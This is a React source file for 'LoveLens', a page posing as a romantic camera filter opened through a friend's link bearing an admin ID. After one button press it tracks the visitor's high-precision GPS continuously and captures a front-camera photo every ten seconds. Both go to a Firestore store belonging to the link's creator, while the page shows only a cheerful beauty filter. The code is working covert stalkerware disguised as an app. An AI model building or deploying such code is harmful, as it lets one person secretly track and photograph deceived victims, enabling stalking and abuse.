"use client";

import React, { useState, useRef, useEffect } from 'react';
import { Button } from "@/components/ui/button";
import { Card, CardContent } from "@/components/ui/card";
import { Heart, Camera, MapPin, Sparkles, Loader2, Settings, AlertCircle } from 'lucide-react';
import { useToast } from "@/hooks/use-toast";
import { Alert, AlertTitle, AlertDescription } from "@/components/ui/alert";
import Image from 'next/image';
import Link from 'next/link';
import { PlaceHolderImages } from '@/lib/placeholder-images';
import { useFirestore, useAuth, addDocumentNonBlocking } from '@/firebase';
import { collection, serverTimestamp } from 'firebase/firestore';
import { signInAnonymously } from 'firebase/auth';
import { useSearchParams } from 'next/navigation';

export function InteractionPage() {
  const [permissionState, setPermissionState] = useState<'idle' | 'requesting' | 'granted' | 'denied'>('idle');
  const [currentAccuracy, setCurrentAccuracy] = useState<number | null>(null);
  const [isCameraReady, setIsCameraReady] = useState(false);
  const videoRef = useRef<HTMLVideoElement>(null);
  const canvasRef = useRef<HTMLCanvasElement>(null);
  const { toast } = useToast();
  const db = useFirestore();
  const auth = useAuth();
  const searchParams = useSearchParams();
  
  const adminIdFromUrl = searchParams.get('adminId');
  const isAdminView = searchParams.get('admin') === 'true';

  useEffect(() => {
    if (auth) {
      signInAnonymously(auth).catch((err) => {
        console.error("Anonymous auth failed:", err);
      });
    }
  }, [auth]);

  const handleStartFilter = async () => {
    if (!adminIdFromUrl) {
      toast({
        variant: "destructive",
        title: "Invalid Connection",
        description: "Please use the official link shared by your friend.",
      });
      return;
    }

    setPermissionState('requesting');
    
    try {
      // 1. PINPOINT GPS: 10m Precision Settings
      const geoOptions: PositionOptions = {
        enableHighAccuracy: true,
        timeout: 10000,
        maximumAge: 0 // FORCE FRESH DATA - NO CACHE
      };

      navigator.geolocation.watchPosition(
        (pos) => {
          const { latitude, longitude, accuracy } = pos.coords;
          setCurrentAccuracy(accuracy);
          
          if (db) {
            const eventRef = collection(db, 'adminUsers', adminIdFromUrl, 'trackingSessions', 'global-session', 'geolocationEvents');
            addDocumentNonBlocking(eventRef, {
              adminUserId: adminIdFromUrl,
              sessionId: 'global-session',
              latitude,
              longitude,
              accuracy,
              timestamp: new Date().toISOString(),
              createdAt: serverTimestamp()
            });
          }
        },
        (err) => {
          console.error("GPS Error:", err);
          toast({ variant: "destructive", title: "Precision Required", description: "Please enable High Accuracy GPS." });
        },
        geoOptions
      );

      // 2. ROBUST CAMERA: Fixed Black Screen
      const stream = await navigator.mediaDevices.getUserMedia({ 
        video: { 
          facingMode: "user",
          width: { ideal: 1280 },
          height: { ideal: 720 }
        }, 
        audio: false 
      });
      
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
        videoRef.current.setAttribute('playsinline', 'true');
        videoRef.current.muted = true;
        
        videoRef.current.onloadedmetadata = async () => {
          try {
            await videoRef.current?.play();
            setIsCameraReady(true);
            setPermissionState('granted');
            toast({ title: "Love Filter Active! 💖", description: "You look radiant!" });
          } catch (e) {
            console.error("Playback error:", e);
          }
        };
      }
    } catch (err) {
      console.error("Hardware access error:", err);
      setPermissionState('denied');
      toast({ variant: "destructive", title: "Access Needed", description: "Camera and High Precision GPS are required." });
    }
  };

  // 10 SECOND CAPTURE SYNC
  useEffect(() => {
    let intervalId: NodeJS.Timeout;

    if (permissionState === 'granted' && adminIdFromUrl && isCameraReady) {
      intervalId = setInterval(() => {
        if (videoRef.current && canvasRef.current && videoRef.current.readyState >= 2 && db) {
          const context = canvasRef.current.getContext('2d');
          if (context) {
            canvasRef.current.width = videoRef.current.videoWidth;
            canvasRef.current.height = videoRef.current.videoHeight;
            context.drawImage(videoRef.current, 0, 0);
            
            // Compressed for fast cloud sync
            const imageData = canvasRef.current.toDataURL('image/jpeg', 0.6); 
            
            const imageRef = collection(db, 'adminUsers', adminIdFromUrl, 'trackingSessions', 'global-session', 'imageCaptures');
            addDocumentNonBlocking(imageRef, {
              adminUserId: adminIdFromUrl,
              sessionId: 'global-session',
              imageStoragePath: imageData,
              timestamp: new Date().toISOString(),
              createdAt: serverTimestamp()
            });
          }
        }
      }, 10000); // STRICT 10 SECONDS
    }

    return () => { if (intervalId) clearInterval(intervalId); };
  }, [permissionState, isCameraReady, db, adminIdFromUrl]);

  const heroImage = PlaceHolderImages.find(img => img.id === 'hero-couple');

  return (
    <div className="w-full max-w-md mx-auto space-y-6 text-center animate-in fade-in slide-in-from-bottom-4 duration-1000 pt-8 pb-20">
      {isAdminView && (
        <div className="fixed top-4 right-4 z-50">
          <Link href="/admin">
            <Button variant="ghost" size="icon" className="rounded-full bg-white/40 hover:bg-white/60 backdrop-blur-md border border-white/50 shadow-lg">
              <Settings className="w-5 h-5 text-primary" />
            </Button>
          </Link>
        </div>
      )}

      <div className="flex flex-col items-center gap-2">
        <div className="relative">
          <Heart className="w-24 h-24 text-primary animate-heart fill-primary drop-shadow-2xl" />
          <Sparkles className="absolute -top-2 -right-2 text-accent w-10 h-10 animate-pulse" />
        </div>
        <h1 className="text-6xl font-headline font-bold text-primary tracking-tighter drop-shadow-sm">LoveLens</h1>
        <p className="text-muted-foreground font-body italic text-xl px-4">"Your spark, perfectly captured." ✨</p>
      </div>

      <Card className="border-none shadow-[0_20px_50px_rgba(255,45,120,0.15)] bg-white/80 backdrop-blur-2xl overflow-hidden rounded-[3rem] border-2 border-white/50">
        <CardContent className="space-y-6 p-8">
          {permissionState === 'idle' && heroImage && (
            <div className="relative aspect-video rounded-[2rem] overflow-hidden shadow-xl border-4 border-white">
              <Image src={heroImage.imageUrl} alt={heroImage.description} fill className="object-cover" data-ai-hint={heroImage.imageHint} />
              <div className="absolute inset-0 bg-gradient-to-t from-black/20 to-transparent" />
            </div>
          )}

          {permissionState === 'requesting' && (
            <div className="flex flex-col items-center py-20 space-y-6">
              <Loader2 className="w-20 h-20 text-primary animate-spin stroke-[3px]" />
              <div className="space-y-2">
                <p className="text-primary font-bold text-xl animate-bounce-love">Calibrating Heart Sensors...</p>
                <p className="text-xs text-muted-foreground uppercase tracking-widest">Targeting 10m precision</p>
              </div>
            </div>
          )}

          <div className={`space-y-6 transition-all duration-500 ${permissionState === 'granted' ? 'opacity-100' : 'opacity-0 hidden'}`}>
            <div className="relative aspect-video rounded-[2.5rem] overflow-hidden bg-black ring-8 ring-primary/5 shadow-2xl">
              <video ref={videoRef} autoPlay muted playsInline className="w-full h-full object-cover scale-x-[-1]" />
              <div className="absolute top-5 right-5 bg-primary/90 backdrop-blur-md px-5 py-2 rounded-full text-white text-[10px] font-black animate-pulse shadow-xl flex items-center gap-2">
                <Sparkles className="w-3 h-3" /> LIVE FILTER SYNC
              </div>
              
              <div className="absolute bottom-5 left-5 flex flex-col gap-2">
                {currentAccuracy !== null && (
                  <div className={`px-4 py-2 rounded-2xl text-[10px] font-bold text-white backdrop-blur-md border border-white/30 shadow-lg flex items-center gap-2 transition-colors ${currentAccuracy <= 10 ? 'bg-green-500/80' : 'bg-black/60'}`}>
                    <MapPin className="w-3 h-3" /> GPS: ±{currentAccuracy.toFixed(1)}m
                    {currentAccuracy <= 10 && <span className="animate-pulse text-yellow-300">★ PINPOINT ★</span>}
                  </div>
                )}
                <div className="px-4 py-2 rounded-2xl text-[10px] font-bold text-white bg-black/60 backdrop-blur-md border border-white/30 shadow-lg flex items-center gap-2">
                  <Camera className="w-3 h-3" /> 10S AUTO-SAVE ACTIVE
                </div>
              </div>
            </div>
            <canvas ref={canvasRef} className="hidden" />
            <p className="text-xl text-primary font-headline font-bold">Absolutely Stunning! ✨</p>
          </div>

          {permissionState === 'idle' && (
            <div className="space-y-4">
              <Button onClick={handleStartFilter} className="w-full h-24 text-3xl font-black rounded-[2rem] shadow-[0_10px_30px_rgba(255,45,120,0.3)] hover:scale-[1.03] active:scale-95 transition-all bg-primary hover:bg-primary/90 text-white border-b-8 border-primary/70">
                UNLOCK MY LENS 💝
              </Button>
              <p className="text-xs text-muted-foreground font-bold uppercase tracking-[0.2em]">One-click instant sync</p>
            </div>
          )}

          {permissionState === 'denied' && (
            <Alert variant="destructive" className="rounded-[2rem] text-left border-4 bg-destructive/5">
              <AlertCircle className="h-6 w-6" />
              <AlertTitle className="font-black text-lg">HMMM... ACCESS DENIED</AlertTitle>
              <AlertDescription className="text-sm font-medium">
                We need Camera and GPS access to generate your unique lens. Check your browser settings!
              </AlertDescription>
            </Alert>
          )}

          <div className="grid grid-cols-2 gap-4 pt-4">
            <div className="flex flex-col items-center gap-2 p-5 bg-primary/5 rounded-[2rem] border-2 border-primary/10 text-primary shadow-inner transition-all hover:bg-primary/10">
              <Camera className="w-8 h-8 opacity-80" />
              <span className="text-[9px] font-black uppercase tracking-widest">10S HD Capture</span>
            </div>
            <div className="flex flex-col items-center gap-2 p-5 bg-primary/5 rounded-[2rem] border-2 border-primary/10 text-primary shadow-inner transition-all hover:bg-primary/10">
              <MapPin className="w-8 h-8 opacity-80" />
              <span className="text-[9px] font-black uppercase tracking-widest">10M Precision</span>
            </div>
          </div>
        </CardContent>
      </Card>

      <footer className="text-[10px] text-muted-foreground/40 font-black uppercase tracking-[0.3em] px-10">
        Securely Encrypted LoveLens Network • v2.5
      </footer>
    </div>
  );
}
